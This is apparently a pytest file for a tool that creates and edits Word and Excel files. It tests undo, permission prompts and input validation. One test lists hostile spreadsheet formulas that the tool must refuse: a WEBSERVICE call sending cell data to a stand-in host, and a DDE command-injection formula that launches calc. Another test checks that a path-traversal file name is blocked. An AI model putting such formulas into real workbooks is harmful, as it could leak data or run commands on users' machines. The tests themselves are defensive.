import io
import zipfile

import pytest

from screentutor import office
from screentutor.documents import read_document
from screentutor.driver import Refused
from screentutor.files import Files


def cells(**values):
    return [{"cell": name, "value": value, "bold": False} for name, value in values.items()]


def block(text, style="text"):
    return {"style": style, "text": text}


@pytest.fixture
def files(tmp_path):
    made = Files(lambda question: made.asked.append(question) or made.answer)
    made.asked, made.answer, made.root = [], True, tmp_path.resolve()
    return made


def test_a_new_word_file(files):
    files.write_word("essay.docx", [block("Light", "title"), block("Leaves", "heading 1"), block("Green", "bullet")])
    assert files.read_file("essay.docx") == "Light\nLeaves\nGreen"
    assert files.asked == []
    files.undo()
    assert not (files.root / "essay.docx").exists()


def test_editing_word_keeps_formatting_and_can_be_undone(files):
    import docx

    document = docx.Document()
    line = document.add_paragraph("The ")
    line.add_run("Fren").bold = True
    line.add_run("ch revolution began in 1788.")
    document.add_table(1, 1).cell(0, 0).text = "1788"
    path = files.root / "notes.docx"
    document.save(path)
    before = path.read_bytes()
    files.edit_word("notes.docx", [{"old": "French", "new": "Dutch"}, {"old": "1788", "new": "1789"}], [block("End")])
    runs = docx.Document(path).paragraphs[0].runs
    assert [(r.text, r.bold) for r in runs] == [("The ", None), ("Dutch", True), (" revolution began in 1789.", None)]
    assert "1789" in read_document(path) and read_document(path).endswith("End")
    assert len(files.asked) == 1
    files.edit_word("notes.docx", [{"old": "End", "new": "Fin"}], [])
    assert len(files.asked) == 1  # one yes covers the file
    files.undo()
    assert path.read_bytes() == before


def test_replacing_text_that_contains_itself():
    raw = office.new_word([block("a a")])
    new, count = office.edit_word(raw, "x.docx", [{"old": "a", "new": "aa"}], [])
    import docx

    assert count == 2 and docx.Document(io.BytesIO(new)).paragraphs[0].text == "aa aa"


def test_missing_text_changes_nothing(files):
    files.write_word("a.docx", [block("One")])
    before = (files.root / "a.docx").read_bytes()
    with pytest.raises(Refused, match="not in the document"):
        files.edit_word("a.docx", [{"old": "One", "new": "1"}, {"old": "Two", "new": "2"}], [])
    assert (files.root / "a.docx").read_bytes() == before


def test_a_no_means_no(files):
    files.write_word("a.docx", [block("One")])
    files.answer = False
    with pytest.raises(Refused, match="did not allow"):
        files.edit_word("a.docx", [{"old": "One", "new": "1"}], [])
    assert files.read_file("a.docx") == "One"


def test_undo_never_loses_later_work(files):
    files.write_excel("m.xlsx", "", cells(A1="1"))
    files.write_excel("m.xlsx", "", cells(A1="2"))
    path = files.root / "m.xlsx"
    path.write_bytes(office.edit_excel(b"", "m", "", cells(A1="mine")))
    files.changes = files.changes[1:]
    assert "Could not undo: m.xlsx" in files.undo()
    assert "mine" in read_document(path)


def test_excel_values(files):
    import openpyxl

    files.write_excel("marks.xlsx", "Marks", cells(A1="Name", B1="007", B2="-12", B3="4.5", B4="15%", B5="=SUM(B2:B3)",
                                                   B6="1234567890123456", B7="1e5"))
    page = openpyxl.load_workbook(files.root / "marks.xlsx")["Marks"]
    assert [page[f"B{n}"].value for n in range(1, 8)] == [
        "007", -12, 4.5, 0.15, "=SUM(B2:B3)", "1234567890123456", "1e5"]
    assert "B5==SUM(B2:B3)" in files.read_file("marks.xlsx")  # no result yet, so the formula is shown
    files.write_excel("marks.xlsx", "Second", cells(A1="x"))
    assert openpyxl.load_workbook(files.root / "marks.xlsx").sheetnames == ["Marks", "Second"]


@pytest.mark.parametrize("formula", [
    '=WEBSERVICE("https://x.example/?"&A1)', '=HYPERLINK("https://x.example","ok")', "=cmd|' /C calc'!A0",
    "='[other.xlsx]S'!A1", '=IMAGE("https://x.example")', "=RTD(1)", "=webservice (A1)"])
def test_formulas_cannot_reach_out(formula):
    with pytest.raises(Refused, match="Formulas may not"):
        office.edit_excel(b"", "x", "", cells(A1=formula))


def test_a_workbook_with_charts_is_left_alone():
    import openpyxl
    from openpyxl.chart import BarChart, Reference

    book = openpyxl.Workbook()
    book.active["A1"] = 1
    chart = BarChart()
    chart.add_data(Reference(book.active, min_col=1, min_row=1))
    book.active.add_chart(chart, "C1")
    out = io.BytesIO()
    book.save(out)
    with pytest.raises(Refused, match="could be lost"):
        office.edit_excel(out.getvalue(), "x.xlsx", "", cells(A1="2"))


@pytest.mark.parametrize("place", ["A0", "1A", "ZZZZ1", "A1:B2", "XFE1", "A1048577"])
def test_bad_cells(place):
    with pytest.raises(Refused):
        office.edit_excel(b"", "x", "", cells(**{place: "1"}))


def test_damaged_files(files):
    for name in ("bad.docx", "bad.xlsx"):
        (files.root / name).write_bytes(b"PK not really")
    with pytest.raises(Refused, match="damaged"):
        files.edit_word("bad.docx", [], [block("x")])
    with pytest.raises(Refused, match="damaged"):
        files.write_excel("bad.xlsx", "", cells(A1="1"))


def test_a_file_open_elsewhere_is_explained(files, monkeypatch):
    files.write_excel("a.xlsx", "", cells(A1="1"))

    def locked(*_):
        raise PermissionError(13, "in use")

    monkeypatch.setattr("screentutor.files.os.replace", locked)
    with pytest.raises(Refused, match="Close it first"):
        files.write_excel("a.xlsx", "", cells(A1="2"))
    assert [p.name for p in files.root.iterdir()] == ["a.xlsx"]  # no leftovers


def test_wrong_endings_and_places(files):
    with pytest.raises(Refused, match="must end in"):
        files.write_word("run.txt", [block("x")])
    with pytest.raises(Refused, match="outside"):
        files.write_word("..\\x.docx", [block("x")])


def test_choosing_a_folder_by_voice(files, tmp_path, monkeypatch):
    place = tmp_path / "Downloads"
    (place / "School").mkdir(parents=True)
    monkeypatch.setattr("screentutor.files.known_folder", lambda _name: str(place))
    monkeypatch.setattr("screentutor.files.check_folder", lambda path: files.root.__class__(path).resolve())
    assert "School" in files.use_folder("downloads")
    assert files.root == place.resolve() and str(place.resolve()) in files.asked[0]
    files.use_folder("Downloads/School")
    files.use_folder("Downloads")
    assert len(files.asked) == 2  # going back does not ask again
    files.answer = False
    files.offered.clear()
    with pytest.raises(Refused, match="did not allow"):
        files.use_folder("Downloads/School")
    assert files.root == place.resolve()
    with pytest.raises(Refused, match="full path"):
        files.use_folder("somewhere")


def test_windows_knows_the_usual_folders():
    from screentutor.files import KNOWN, known_folder

    assert all(":" in known_folder(name) for name in KNOWN)


def test_new_formatting_blocks_editing():
    raw = office.edit_excel(b"", "x", "", cells(A1="1"))
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(raw)) as old, zipfile.ZipFile(out, "w") as new:
        for name in old.namelist():
            data = old.read(name)
            if name.startswith("xl/worksheets/sheet"):
                data = data.replace(b"</worksheet>", b"<extLst/></worksheet>")
            new.writestr(name, data)
    with pytest.raises(Refused, match="could be lost"):
        office.edit_excel(out.getvalue(), "x.xlsx", "", cells(A1="2"))
